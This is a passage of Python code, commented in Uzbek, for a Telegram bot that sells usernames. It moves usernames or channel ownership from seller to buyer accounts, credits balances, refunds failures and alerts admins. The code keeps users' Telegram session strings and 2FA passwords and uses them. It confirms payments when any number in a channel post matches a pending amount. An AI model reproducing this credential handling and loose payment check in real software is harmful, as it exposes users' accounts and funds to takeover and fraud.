                if is_auc and _lr['current_bid']:
                    listing_price = int(_lr['current_bid'])
                else:
                    listing_price = int(_lr['price'])
                seller_user_data = await get_user(seller_id)
                is_premium = seller_user_data.get('is_premium', 0) if seller_user_data else 0
                fee = 0.05 if is_premium else 0.10
                seller_net = int(listing_price * (1 - fee))
    except Exception as le:
        logger.warning(f"Listing ma'lumotlarini olishda xato: {le}")

    try:
        if not seller_is_stealth:
            await seller_client.connect()
        if not buyer_is_stealth:
            await buyer_client.connect()

        # ── OLDINDAN: target_channel va is_personal_profile ni aniqlaymiz ──
        try:
            entity = await seller_client.get_entity(username)
            if hasattr(entity, 'broadcast') or hasattr(entity, 'megagroup'):
                target_channel = entity
                logger.info(f"🎯 @{username} kanal sifatida aniqlandi (ID: {entity.id})")
            else:
                me_user = await seller_client.get_me()
                if me_user and entity.id == me_user.id:
                    is_personal_profile = True
                    logger.info(f"🎯 @{username} shaxsiy profil sifatida aniqlandi")
        except Exception as ee:
            logger.warning(f"get_entity orqali aniqlash xato ({ee}), GetAdminedPublicChannels sinab ko'rilmoqda...")

        # Agar get_entity topilmasa, sotuvchi kanallaridan qidirish
        if not target_channel and not is_personal_profile:
            try:
                res = await seller_client(GetAdminedPublicChannelsRequest(by_location=False, check_limit=False))
                for ch in res.chats:
                    if getattr(ch, 'username', '').lower() == username.lower():
                        target_channel = ch
                        logger.info(f"🎯 @{username} GetAdminedPublicChannels orqali topildi (ID: {ch.id})")
                        break
            except Exception as gce:
                logger.warning(f"GetAdminedPublicChannels xato: {gce}")

        # Profil tekshiruvi fallback
        if not target_channel and not is_personal_profile:
            try:
                me_user = await seller_client.get_me()
                if me_user and me_user.username and me_user.username.lower() == username.lower():
                    is_personal_profile = True
                    logger.info(f"🎯 @{username} shaxsiy profil sifatida aniqlandi (get_me fallback)")
            except Exception:
                pass

        if not target_channel and not is_personal_profile:
            raise ValueError(f"@{username} sotuvchi ({seller_id}) akkauntida topilmadi! Sotuvchi username'ni o'zgartirgan bo'lishi mumkin.")

        # ── QADAM 1: Kanal egaligini o'tkazishga urinib ko'ramiz (Agarda username kanalda bo'lsa) ──
        # Agar 2FA paroli bor bo'lsa — eng xavfsiz yo'l: EditCreatorRequest (username hech chiqmaydi)
        # Agar 2FA yo'q yoki xato — 2-yo'l: release-and-claim
        ownership_transferred = False
        if target_channel:
            password = seller.get('tg_password')
            if password:
                try:
                    logger.info(f"👑 Kanal egaligini o'tkazish sinab ko'rilmoqda (2FA bor)... (Kanal: {target_channel.id})")
                    from telethon.tl.functions.channels import JoinChannelRequest, EditAdminRequest, EditCreatorRequest
                    from telethon.tl.types import ChatAdminRights

                    # 1. Xaridorni kanalga qo'shamiz
                    try:
                        await buyer_client(JoinChannelRequest(channel=target_channel))
                        logger.info("✅ Xaridor kanalga qo'shildi")
                    except Exception as je:
                        logger.warning(f"Xaridor kanalga qo'shila olmadi (ehtimol allaqachon a'zo): {je}")

                    # 2. Xaridor entity olish
                    buyer_peer = None
                    try:
                        participants = await seller_client.get_participants(target_channel)
                        for p in participants:
                            if p.id == buyer_id:
                                buyer_peer = p
                                logger.info(f"✅ Xaridor kanal a'zolari ichida topildi (ID: {buyer_id})")
                                break
                    except Exception as pe:
                        logger.warning(f"Kanal a'zolarini o'qishda xatolik: {pe}")

                    if buyer_peer is None:
                        try:
                            buyer_me = await buyer_client.get_me()
                            buyer_peer = await seller_client.get_input_entity(buyer_me.username or buyer_id)
                            logger.info("✅ Xaridor entity username orqali olindi")
                        except Exception as bpe:
                            logger.warning(f"Buyer peer resolve xatoligi: {bpe}")

                    if buyer_peer is None:
                        raise Exception("Xaridor entity topilmadi")

                    # 3. Xaridorni admin qilish
                    admin_rights = ChatAdminRights(
                        post_messages=True, add_admins=True, change_info=True,
                        invite_users=True, pin_messages=True, manage_call=True,
                        other=True, delete_messages=True, ban_users=True, edit_messages=True
                    )
                    await seller_client(EditAdminRequest(
                        channel=target_channel, user_id=buyer_peer,
                        admin_rights=admin_rights, rank="Yangi egasi"
                    ))
                    logger.info("✅ Xaridor kanalda admin qilindi")

                    # 4. Egalikni o'tkazamiz (EditCreatorRequest + 2FA)
                    from telethon.password import compute_check
                    from telethon.tl.functions.account import GetPasswordRequest
                    pass_info = await seller_client(GetPasswordRequest())
                    input_srp = compute_check(pass_info, password)
                    await seller_client(EditCreatorRequest(
                        channel=target_channel, user_id=buyer_peer, password=input_srp
                    ))
                    ownership_transferred = True
                    released = True
                    assigned = True
                    new_channel_id = target_channel.id
                    logger.info(f"🎉 KANAL EGALIGI TO'LIQ O'TKAZILDI! @{username} endi xaridorniki.")
                except Exception as ote:
                    logger.warning(f"EditCreatorRequest o'xshamadi ({type(ote).__name__}: {ote}), release-and-claim ga o'tamiz...")
                    # 2FA bilan ham o'xshamasa — release-and-claim ga o'tamiz
            else:
                logger.info("2FA paroli yo'q — bevosita release-and-claim usulida o'tamiz")

        # ── QADAM 2: Agarda egalik o'tmagan bo'lsa, bo'shatib-biriktirib o'tkazamiz ──
        if not ownership_transferred:

            # ── 2.0: Xaridor client autorlanganmi? ──
            buyer_authorized = False
            try:
                buyer_authorized = await buyer_client.is_user_authorized()
            except Exception as _ae:
                logger.warning(f"Buyer is_user_authorized xato: {_ae}")
            if not buyer_authorized:
                raise ValueError(
                    f"Xaridor ({buyer_id}) Telegram sessiyasi yaroqsiz yoki muddati o'tgan. "
                    f"Xaridor Akkaunt bo'limida sessiyasini yangilashi kerak."
                )
            logger.info(f"Buyer authorized confirmed (buyer_id={buyer_id})")

            # ── 2.0.1: Xaridor jamoat kanallari (public channels) limitiga yetmaganmi? ──
            try:
                from telethon.tl.functions.channels import GetAdminedPublicChannelsRequest
                admined_channels = await buyer_client(GetAdminedPublicChannelsRequest(by_location=False, check_limit=False))
                public_count = len(admined_channels.chats)

                buyer_me = await buyer_client.get_me()
                is_premium_buyer = getattr(buyer_me, 'premium', False)
                limit = 20 if is_premium_buyer else 10

                if public_count >= limit:
                    raise ValueError(
                        f"Xaridor ommaviy kanallar limitiga yetgan ({public_count}/{limit}). "
                        f"Iltimos, Telegram akkauntingizdan kamida bitta ommaviy (public) kanalni o'chiring yoki shaxsiy profilga o'tkazing, so'ng qayta urinib ko'ring."
                    )
                logger.info(f"✅ Xaridor jamoat kanallari soni tekshirildi: {public_count}/{limit}")
            except Exception as le:
                if "limit" in str(le).lower() or isinstance(le, ValueError):
                    raise le
                logger.warning(f"Ommaviy kanallar sonini tekshirishda kutilmagan xato: {le}")

            new_channel_entity = None

            # Sotuvchidan username ni bo'shatamiz
            if target_channel:
                try:
                    await seller_client(UpdateUsernameRequest(channel=target_channel, username=""))
                    released = True
                    logger.info(f"✅ @{username} kanaldan bo'shatildi")
                except Exception:
                    try:
                        await seller_client(DeleteChannelRequest(channel=target_channel))
                        released = True
                        logger.info(f"✅ @{username} bor kanal o'chirildi (username bo'shadi)")
                    except Exception as de:
                        logger.error(f"Sotuvchi kanalini o'chirishda xato: {de}")
            else:
                if is_personal_profile:
                    await seller_client(AccountUpdateUsernameRequest(username=""))
                    released = True
                    logger.info(f"✅ @{username} shaxsiy profildan bo'shatildi")

            if not released:
                raise ValueError(
                    f"@{username} sotuvchi ({seller_id}) akkauntida topilmadi! "
                    f"Sotuvchi username'ni o'zgartirgan bo'lishi mumkin."
                )

            # ── 2.2: Bo'shatgandan keyin xaridorga DARHOL profilga o'rnatamiz ──
            # Imkon qadar tez bo'lishi kerak — release va claim orasidagi vaqtni minimumga tushiramiz
            await asyncio.sleep(0.05)

            assigned = False
            last_assign_err = None

            logger.info(f"🔄 PROFIL usuli (birinchi): @{username} -> xaridor profili...")
            # Dastlab juda tez urinishlar, keyin sekinroq (backoff)
            PROF_DELAYS = [0, 0, 0.05, 0.1, 0.2, 0.3, 0.5, 0.8, 1.0, 1.5,
                           2.0, 2.0, 2.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0,
                           3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0,
                           3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0,
                           3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0,
                           3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0]
            for attempt in range(60):
                try:
                    await buyer_client(AccountUpdateUsernameRequest(username=username))
                    assigned = True
                    is_personal_profile = True
                    new_channel_id = None
                    logger.info(f"✅ @{username} xaridor PROFILIGA biriktirildi (urinish #{attempt+1})")
                    break
                except UsernameNotModifiedError:
                    # Username allaqachon shu foydalanuvchida — muvaffaqiyat!
                    assigned = True
                    is_personal_profile = True
                    new_channel_id = None
                    logger.info(f"✅ @{username} profilga biriktirildi (UsernameNotModified - allaqachon o'rnatilgan)")
                    break
                except UsernameOccupiedError as uoe:
                    # Username band - bu xaridor o'zi uchun allaqachon o'rnatib bo'lganligi bo'lishi mumkin
                    # yoki boshqa birovi olganligi. Tekshirib ko'ramiz:
                    try:
                        _buyer_me = await buyer_client.get_me()
                        if _buyer_me and _buyer_me.username and _buyer_me.username.lower() == username.lower():
                            assigned = True
                            is_personal_profile = True
                            new_channel_id = None
                            logger.info(f"✅ @{username} UsernameOccupied — lekin xaridorda allaqachon o'rnatilgan! Muvaffaqiyat.")
                            break
                        else:
                            logger.warning(f"⚠️ UsernameOccupied #{attempt+1}: @{username} xaridorda yo'q, boshqa birovi olgan bo'lishi mumkin.")
                            last_assign_err = uoe
                            # Biroz kutamiz — Telegram ba'zan kechikib bo'shatadi
                            delay = PROF_DELAYS[min(attempt, len(PROF_DELAYS) - 1)]
                            if delay > 0:
                                await asyncio.sleep(delay)
                    except Exception as check_err:
                        logger.warning(f"UsernameOccupied tekshirishda xato: {check_err}")
                        last_assign_err = uoe
                        delay = PROF_DELAYS[min(attempt, len(PROF_DELAYS) - 1)]
                        if delay > 0:
                            await asyncio.sleep(delay)
                except FloodWaitError as fw:
                    wait = min(fw.seconds + 1, 30)
                    logger.warning(f"FloodWait {wait}s xaridor profil assign #{attempt+1}")
                    await asyncio.sleep(wait)
                except UsernameInvalidError as ui:
                    logger.error(f"Username format xato: {ui}")
                    last_assign_err = ui
                    break
                except Exception as ae:
                    last_assign_err = ae
                    delay = PROF_DELAYS[min(attempt, len(PROF_DELAYS) - 1)]
                    logger.warning(f"Profil assign #{attempt+1}/60 xato ({delay}s): {type(ae).__name__}: {ae}")
                    if delay > 0:
                        await asyncio.sleep(delay)

            # ── 2.3: Profil bo'lmasa — kanal yaratib urinamiz ──
            if not assigned:
                logger.info(f"⚠️ Profil usuli muvaffaqiyatsiz (60 urinish) — KANAL usuli sinab ko'rilmoqda...")
                try:
                    created = await buyer_client(CreateChannelRequest(
                        title=f"Usernamechi: @{username}",
                        about="Bu kanal Usernamechi orqali sotib olingan username saqlanishi uchun.",
                        megagroup=False
                    ))
                    new_channel_entity = created.chats[0]
                    new_channel_id = new_channel_entity.id
                    logger.info(f"✅ Xaridor kanali yaratildi: {new_channel_id}")
                    await asyncio.sleep(1.0)
                except Exception as ce:
                    logger.error(f"Xaridor kanali yaratishda xato: {ce}")
                    last_assign_err = ce

                if new_channel_entity:
                    CHAN_DELAYS = [0, 0, 0.05, 0.1, 0.2, 0.3, 0.5, 0.8, 1.0, 1.5,
                                   2.0, 2.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0,
                                   3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0, 3.0]
                    for attempt in range(30):
                        try:
                            await buyer_client(UpdateUsernameRequest(channel=new_channel_entity, username=username))
                            assigned = True
                            logger.info(f"✅ @{username} xaridor KANALIGA biriktirildi (urinish #{attempt+1})")
                            break
                        except UsernameNotModifiedError:
                            assigned = True
                            break
                        except UsernameOccupiedError:
                            # Kanalda ham band bo'lsa, buyer profil tekshiramiz
                            try:
                                _bm = await buyer_client.get_me()
                                if _bm and _bm.username and _bm.username.lower() == username.lower():
                                    assigned = True
                                    is_personal_profile = True
                                    new_channel_id = None
                                    logger.info(f"✅ @{username} kanal assign xato bo'ldi, lekin profilda bor — Muvaffaqiyat!")
                                    break
                            except Exception: pass
                            delay = CHAN_DELAYS[min(attempt, len(CHAN_DELAYS) - 1)]
                            if delay > 0:
                                await asyncio.sleep(delay)
                        except FloodWaitError as fw:
                            await asyncio.sleep(min(fw.seconds + 1, 30))
                        except UsernameInvalidError as ui:
                            logger.error(f"Username format xato (kanal): {ui}")
                            last_assign_err = ui
                            break
                        except Exception as ae:
                            last_assign_err = ae
                            delay = CHAN_DELAYS[min(attempt, len(CHAN_DELAYS) - 1)]
                            logger.warning(f"Kanal assign #{attempt+1}/30 xato ({delay}s): {type(ae).__name__}: {ae}")
                            if delay > 0:
                                await asyncio.sleep(delay)

        if not assigned:
            # ROLLBACK: username ni sotuvchiga qaytarishga urinamiz
            logger.error(f"@{username} xaridorga o'tkazilmadi, rollback...")
            try:
                if target_channel and not is_personal_profile:
                    await seller_client(UpdateUsernameRequest(channel=target_channel, username=username))
                else:
                    await seller_client(AccountUpdateUsernameRequest(username=username))
                logger.info(f"Rollback muvaffaqiyatli: @{username} sotuvchiga qaytarildi")
                rollback_success = True
            except Exception as re_err:
                logger.error(f"Rollback xato @{username}: {re_err}")
                rollback_success = False
            raise last_assign_err or UsernameOccupiedError(request=None)

        # ── QADAM 4: Muvaffaqiyat xabarlari va Balansni yangilash ─────
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as _db:
                # Credit seller balance
                await _db.execute(
                    "UPDATE users SET seller_balance = seller_balance + ? WHERE telegram_id = ?",
                    (seller_net, seller_id)
                )
                if listing_db_id:
                    await _db.execute(
                        "UPDATE listings SET status='sold' WHERE id=?",
                        (listing_db_id,)
                    )
                    await _db.execute(
                        "UPDATE listing_orders SET status='completed' WHERE listing_id=? AND buyer_id=?",
                        (listing_db_id, buyer_id)
                    )
                    # Kanal postini "SOTILDI" holatiga o'tkazamiz
                    asyncio.create_task(update_channel_listing_post(listing_db_id, 'sold'))
                await _db.commit()
                logger.info(f"Transfer muvaffaqiyatli: {seller_net:,} so'm -> seller ({seller_id})")
        except Exception as se_err:
            logger.error(f"Seller balance crediting error @{username}: {se_err}")

        from aiogram.types import InlineKeyboardMarkup, InlineKeyboardButton
        if new_channel_id and not is_personal_profile:
            markup = InlineKeyboardMarkup(inline_keyboard=[
                [InlineKeyboardButton(
                    text="👤 Profilga o'rnatish",
                    callback_data=f"setprofile_{username}_{new_channel_id}"
                )]
            ])
            buyer_msg = (
                f"🎉 <b>Tabriklaymiz!</b>\n\n"
                f"<b>@{username}</b> akkauntingizga muvaffaqiyatli o'tkazildi! 🚀\n"
                f"Hozirda maxsus kanalda saqlanmoqda.\n\n"
                f"Uni o'z profilingizga o'rnatmoqchimisiz?"
            )
        else:
            markup = None
            buyer_msg = (
                f"🎉 <b>Tabriklaymiz!</b>\n\n"
                f"<b>@{username}</b> to'g'ridan-to'g'ri profilingizga "
                f"username sifatida muvaffaqiyatli o'rnatildi! 🚀"
            )

        try:
            await bot.send_message(buyer_id, buyer_msg, reply_markup=markup, parse_mode="HTML")
            
            # Seller notification (Single notification)
            commission_amount = listing_price - seller_net
            buyer_name = buyer.get('first_name', '') or ''
            buyer_uname = buyer.get('username', '') or ''
            buyer_mention = f"@{buyer_uname}" if buyer_uname else buyer_name or f"ID:{buyer_id}"
            
            seller_msg = (
                f"💰 <b>E'loningiz sotildi!</b>\n\n"
                f"🔤 Username: <b>@{username}</b>\n"
                f"👤 Xaridor: <b>{buyer_mention}</b>\n"
                f"─────────────────\n"
                f"Sotuv narxi: <b>{listing_price:,} so'm</b>\n"
                f"Komissiya: <b>-{commission_amount:,} so'm</b>\n"
                f"Savdo hisobingizga: <b>+{seller_net:,} so'm</b> ✅\n\n"
                f"💡 Savdo hisobingizni 'Akkaunt' bo'limidan yechib olishingiz mumkin."
            )
            await bot.send_message(seller_id, seller_msg, parse_mode="HTML")
        except Exception:
            pass

    except Exception as e:
        logger.error(f"Transfer error @{username}: {type(e).__name__} — {e}")
        err_str = str(e).lower()

        # ── REFUND ────────────────────────────────────────────────────
        try:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as _db:
                _db.row_factory = aiosqlite.Row
                refund_price = listing_price

                if refund_price == 0:
                    async with _db.execute(
                        "SELECT id, price, is_auction, current_bid FROM listings WHERE username=? ORDER BY id DESC LIMIT 1",
                        (username,)
                    ) as _c:
                        _lr = await _c.fetchone()
                    if _lr:
                        is_auc = _lr['is_auction'] or 0
                        if is_auc and _lr['current_bid']:
                            refund_price = int(_lr['current_bid'])
                        else:
                            refund_price = int(_lr['price'])
                        listing_db_id = _lr['id']

                if refund_price > 0:
                    await _db.execute(
                        "UPDATE users SET balance = balance + ? WHERE telegram_id = ?",
                        (refund_price, buyer_id)
                    )
                    logger.info(f"REFUND: {refund_price:,} so'm → xaridorga ({buyer_id})")

                if listing_db_id:
                    # Agar username bo'shatilgan bo'lsa, lekin xaridorga o'rnatilmagan bo'lsa va qaytarish (rollback) ham o'xshamasdan qolgan bo'lsa, status 'failed' bo'ladi.
                    # Aks holda (masalan bo'shatilmasdan oldin xato bo'lgan bo'lsa yoki rollback muvaffaqiyatli bo'lsa) 'active' bo'ladi.
                    target_status = 'active'
                    if released and not assigned and not rollback_success:
                        target_status = 'failed'
                        
                        # 🚨 SOS: ADMIN ALERT (USERNAME YO'QOTILDI!)
                        try:
                            # 1. Admin kanali yoki adminlarga favqulodda xabar yuborish
                            alert_msg = (
                                f"🚨 <b>FAVQULODDA XATOLIK: USERNAME YO'QOTILDI!</b> 🚨\n\n"
                                f"🔤 Username: <b>@{username}</b>\n"
                                f"👤 Sotuvchi ID: <code>{seller_id}</code>\n"
                                f"👤 Xaridor ID: <code>{buyer_id}</code>\n"
                                f"💵 Tranzaksiya narxi: <b>{refund_price:,} so'm</b>\n\n"
                                f"⚠️ <b>Tafsilot:</b> Username sotuvchi akkauntidan muvaffaqiyatli bo'shatildi, "
                                f"lekin xaridor akkauntiga biriktirishda xatolik yuz berdi. "
                                f"Shuningdek, uni sotuvchiga qaytarish (Rollback) urinishi ham <b>MUVAFFAQIYATSIZ</b> tugadi!\n\n"
                                f"📢 <b>Zudlik bilan choralar ko'ring:</b> Username band qilinganligini va har ikki "
                                f"akkaunt holatini qo'lda tekshiring!"
                            )
                            
                            # Admin kanaliga jo'natish
                            if ADMIN_CHANNEL and ADMIN_CHANNEL != 0:
                                await bot.send_message(ADMIN_CHANNEL, alert_msg, parse_mode="HTML")
                            
                            # Barcha adminlarga jo'natish
                            for admin_id in ADMIN_IDS:
                                try:
                                    await bot.send_message(admin_id, alert_msg, parse_mode="HTML")
                                except: pass
                                
                            logger.critical(f"🚨 CRITICAL SOS: @{username} lost! Admin alerted.")
                        except Exception as alert_err:
                            logger.error(f"SOS alert sending error: {alert_err}")

                    await _db.execute(
                        "UPDATE listings SET status=? WHERE id=?",
                        (target_status, listing_db_id)
                    )
                    await _db.execute(
                        "UPDATE listing_orders SET status='failed' WHERE listing_id=? AND buyer_id=?",
                        (listing_db_id, buyer_id)
                    )
                await _db.commit()
        except Exception as re:
            logger.error(f"Refund xato @{username}: {re}")

        # ── Foydalanuvchilarga xabar ───────────────────────────────────
        if isinstance(e, ValueError) and ("xavfsizlik" in err_str or "egaligi" in err_str or "2fa" in err_str or "havfsizlik" in err_str):
            try:
                await bot.send_message(
                    seller_id,
                    f"❌ <b>@{username}</b> kanalini o'tkazish bekor qilindi!\n\n"
                    f"<b>Sababi:</b> Kanal egaligini xavfsiz o'tkazib bo'lmadi (2FA parol xato/yo'q yoki sessiya yangiligi sababli Telegram cheklovi).\n"
                    f"⚠️ Username ommaviy bo'shatilmadi, kanal xavfsiz holatda o'zingizda qoldi.\n\n"
                    f"<i>Tavsiya: Akkauntingizda 2FA yoqilganligini tekshiring va uni botga to'g'ri kiritganingizga ishonch hosil qiling.</i>",
                    parse_mode="HTML"
                )
                await bot.send_message(
                    buyer_id,
                    f"❌ <b>@{username}</b> o'tkazilishi bekor qilindi!\n\n"
                    f"<b>Sababi:</b> Sotuvchi kanalini xavfsiz o'tkazishda muammo yuz berdi (2FA yo'qligi yoki Telegram cheklovi).\n"
                    f"⚠️ Username yo'qotilishining oldini olish maqsadida o'tkazma to'xtatildi.\n\n"
                    f"💰 Pulingiz to'liq balansingizga qaytarildi. ✅",
                    parse_mode="HTML"
                )
            except Exception: pass
        elif isinstance(e, (AuthKeyUnregisteredError, UserDeactivatedError)) or \
                "unregistered" in err_str or "deactivated" in err_str:
            await save_session(seller_id, None)
            try:
                await bot.send_message(
                    seller_id,
                    f"❌ <b>@{username}</b> ni o'tkazishda xatolik!\n"
                    f"Telegram sessiyangiz uzilgan. Qayta ulaning.",
                    parse_mode="HTML"
                )
                await bot.send_message(
                    buyer_id,
                    f"❌ <b>@{username}</b> o'tkazilmadi (sotuvchi sessiyasi uzilgan).\n\n"
                    f"💰 Pulingiz to'liq balansingizga qaytarildi. ✅",
                    parse_mode="HTML"
                )
            except Exception: pass
        else:
            err_type = type(e).__name__
            err_detail = str(e)[:100] if str(e) else ''
            try:
                await bot.send_message(
                    seller_id,
                    f"❌ <b>@{username}</b> o'tkazishda xatolik!\n\n"
                    f"Xato: <code>{err_type}</code>\n"
                    f"<i>{err_detail}</i>\n\n"
                    f"Iltimos, admin bilan bog'laning.",
                    parse_mode="HTML"
                )
                await bot.send_message(
                    buyer_id,
                    f"❌ <b>@{username}</b> o'tkazishda texnik xatolik yuz berdi.\n\n"
                    f"Xato turi: <code>{err_type}</code>\n\n"
                    f"💰 Pulingiz to'liq balansingizga qaytarildi. ✅\n\n"
                    f"⚠️ Agar mablag' qaytarilmagan bo'lsa, admin bilan bog'laning.",
                    parse_mode="HTML"
                )
            except Exception: pass
    finally:
        if not seller_is_stealth:
            try: await seller_client.disconnect()
            except Exception: pass
        if not buyer_is_stealth:
            try: await buyer_client.disconnect()
            except Exception: pass



@router.channel_post()
async def auto_payment_handler(message: Message):
    try:
        channel_id = str(message.chat.id)
        target_channel_id = str(await get_setting("payment_channel_id", "0"))
        
        if target_channel_id != "0" and channel_id != target_channel_id:
            return
            
        text = message.text or message.caption or ""
        if not text:
            return
            
        # Minglik ajratuvchi bo'shliq, vergul va nuqtalarni o'chirib normalized qilamiz (masalan: 25 000, 25,000, 25.000 -> 25000)
        normalized = re.sub(r'(?<=\d)[\s,.]+(?=\d{3}(?!\d))', '', text)
        clean_text = re.sub(r'[^0-9]', ' ', normalized)
        numbers = [int(n) for n in clean_text.split() if n.strip()]
        
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            await db.execute("UPDATE topups SET status='expired' WHERE status='pending' AND created_at <= (strftime('%s','now') - 600)")
            await db.commit()
            
            db.row_factory = aiosqlite.Row
            async with db.execute("SELECT id, telegram_id, expected_amount FROM topups WHERE status='pending'") as c:
                pending_topups = await c.fetchall()
                
            for topup in pending_topups:
                amt = int(topup['expected_amount'])
                if amt in numbers:
                    await db.execute("UPDATE topups SET status='completed' WHERE id=?", (topup['id'],))
                    await db.execute("UPDATE users SET balance=balance+? WHERE telegram_id=?", (amt, topup['telegram_id']))
                    await db.commit()
                    
                    try:
                        await message.bot.send_message(
                            topup['telegram_id'], 
                            f"✅ <b>To'lov avtomatik qabul qilindi!</b>\n\nBalansingizga <b>{amt:,} so'm</b> qo'shildi.",
                            parse_mode="HTML"
                        )
                    except:
                        pass
                    
                    try:
                        await message.reply(f"✅ Tasdiqlandi (Topup ID: {topup['id']})")
                    except:
                        pass
                    return # Stop after processing a topup

            # Check marketplace listing orders
            async with db.execute("SELECT lo.id, lo.listing_id, lo.buyer_id, lo.expected_amount, l.seller_id, l.username, l.price, l.is_private, u.is_premium FROM listing_orders lo JOIN listings l ON lo.listing_id = l.id JOIN users u ON l.seller_id = u.telegram_id WHERE lo.status='pending'") as c:
                pending_listings = await c.fetchall()

            for lo in pending_listings:
                amt = int(lo['expected_amount'])
                if amt in numbers:
                    await db.execute("UPDATE listing_orders SET status='completed' WHERE id=?", (lo['id'],))
                    await db.execute("UPDATE listings SET status='sold' WHERE id=?", (lo['listing_id'],))
                    await db.commit()

                    # Kanaldagi postni 'SOTILDI' holatiga o'tkazish
                    asyncio.create_task(update_channel_listing_post(lo['listing_id'], 'sold'))

                    # Start username transfer in background
                    asyncio.create_task(transfer_username(message.bot, lo['seller_id'], lo['buyer_id'], lo['username']))

                    try:
                        await message.reply(f"✅ Tasdiqlandi (Listing Order ID: {lo['id']})")
                    except:
                        pass
                    return # Stop after processing

    except Exception as e:
        logger.error(f"Auto-payment error: {e}")

import time
_channel_sub_cache = {}  # {(user_id, ch_target): (expire_time, is_member)}

async def get_unsubscribed_channels(bot: Bot, user_id: int, bypass_cache: bool = False):
    """Foydalanuvchi obuna bo'lmagan kanallar ro'yxatini qaytaradi."""
    unsubbed = []
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            # Faqat Active bo'lganlarini sort_order bo'yicha olamiz (eski DBda status yo'q bo'lishi mumkinligi uchun try/except qilgandik, migrate_db.py ishlaydi)
            try:
                async with db.execute("SELECT * FROM mandatory_channels WHERE status='Active' ORDER BY sort_order ASC, id ASC") as c:
                    channels = await c.fetchall()
            except:
                async with db.execute("SELECT * FROM mandatory_channels") as c:
                    channels = await c.fetchall()
        
        for ch in channels:
            try:
                # Target identifier aniqlash
                ch_target = None
                if ch['channel_username'] and ch['channel_username'].strip():
                    uname = ch['channel_username'].strip()
                    ch_target = uname if uname.startswith("@") or uname.startswith("-100") else f"@{uname}"
                elif ch['channel_id'] and str(ch['channel_id']).strip():
                    ch_target = str(ch['channel_id']).strip()

                if not ch_target:
                    continue
                    
                # Agar ch_target faqat raqamlardan iborat bo'lsa (minus bilan), int ga o'tkazamiz
                if isinstance(ch_target, str) and ch_target.lstrip('-').isdigit():
                    ch_target = int(ch_target)
                    
                cache_key = (user_id, ch_target)
                now = time.time()
                
                # Keshtan o'qish (Rate limitni oldini olish)
                if not bypass_cache and cache_key in _channel_sub_cache and _channel_sub_cache[cache_key][0] > now:
                    is_member = _channel_sub_cache[cache_key][1]
                else:
                    member = await bot.get_chat_member(chat_id=ch_target, user_id=user_id)
                    is_member = member.status not in ('left', 'kicked', 'banned')
                    
                    # Cache ga yozamiz: Obuna bo'lgan bo'lsa 60 soniya saqlaymiz, aks holda spamni oldini olish uchun 3 soniya
                    expire_time = now + (60 if is_member else 3)
                    _channel_sub_cache[cache_key] = (expire_time, is_member)
                
                if not is_member:
                    unsubbed.append(ch)
            except Exception as e:
                logger.warning(f"Check channel sub error for {dict(ch)}: {e}")
                # Xatolik bo'lsa (masalan bot admin bo'lmasa yoki kanal xato kiritilgan bo'lsa)
                # barcha foydalanuvchilar qulflanib qolmasligi uchun bu kanalni o'tkazib yuboramiz.
    except Exception as e:
        logger.error(f"get_unsubscribed_channels error: {e}")
    return unsubbed

async def grant_pending_referral_bonus(bot: Bot, user_id: int, user_first_name: str, tg_username: str = '', tg_name: str = ''):
    """Majburiy kanallarga obuna bo'lgandan keyin referral bonusini beradi."""
    try:
        async with aiosqlite.connect(DB_PATH, timeout=20.0) as db:
            db.row_factory = aiosqlite.Row
            async with db.execute("SELECT referrer_id FROM pending_referrals WHERE telegram_id=?", (user_id,)) as c:
                row = await c.fetchone()
            if not row or not row['referrer_id']:
                return  # Referral yo'q — hech narsa qilmaymiz

            ref_id = row['referrer_id']

            # ✅ Bonus berish — majburiy obuna o'zi yetarli himoya
            await db.execute("UPDATE users SET balance=balance+1000 WHERE telegram_id=?", (ref_id,))
            await db.execute("DELETE FROM pending_referrals WHERE telegram_id=?", (user_id,))
            await db.commit()

            logger.info(f"✅ Referral bonus: {ref_id} ga +1000 so'm ({user_first_name} obuna bo'ldi)")

            try:
                await bot.send_message(
                    ref_id,
                    f"🎁 <b>Referral Bonus!</b>\n\n"
                    f"Siz taklif qilgan <b>{user_first_name}</b> majburiy kanallarga obuna bo'ldi!\n"
                    f"Balansingizga <b>+1,000 so'm</b> bonus o'tkazildi! 🚀",
                    parse_mode="HTML"
                )
            except Exception:
                pass
    except Exception as e:
        logger.error(f"grant_pending_referral_bonus error: {e}")

# ─── GARANT: USERNAME O'TKAZILGANINI AVTOMATIK TEKSHIRISH ─────────────────
# active_garant_verifiers: guruh chat_id → asyncio.Task (bir xil guruh uchun ikki marta task ochilishini oldini oladi)
active_garant_verifiers: dict[int, asyncio.Task] = {}

async def delete_telegram_group(group_chat_id: int):
    """
    Guruhni barcha foydalanuvchilar va bot uchun butunlay o'chirib yuboradi:
    1. Admin user session orqali guruhdagi barcha a'zolarni (xaridor, sotuvchi, bot) kick qiladi (DeleteChatUserRequest).
    2. Admin o'zi ham guruhdan chiqadi.
    Natijada guruh hammadan butunlay yo'qoladi.
    """
    logger.info(f"🗑️ Guruhni butunlay o'chirish boshlandi: {group_chat_id}")
    from telethon import TelegramClient
    from telethon.sessions import StringSession
    from telethon.tl.functions.messages import DeleteChatUserRequest, GetFullChatRequest

    admin_client = None
    admin_client_is_stealth = False
    try:
        if not ADMIN_IDS:
            logger.error("delete_telegram_group: ADMIN_IDS bo'sh.")
            return

        main_admin_id = ADMIN_IDS[0]
        admin_client = stealth_clients.get(main_admin_id)
        admin_client_is_stealth = admin_client is not None

        if not admin_client:
            async with aiosqlite.connect(DB_PATH, timeout=20.0) as _db:
                _db.row_factory = aiosqlite.Row
                async with _db.execute(
                    "SELECT session_string FROM users WHERE telegram_id=?", (main_admin_id,)
                ) as _cur:
                    admin_row = await _cur.fetchone()
            if not admin_row or not admin_row['session_string']:
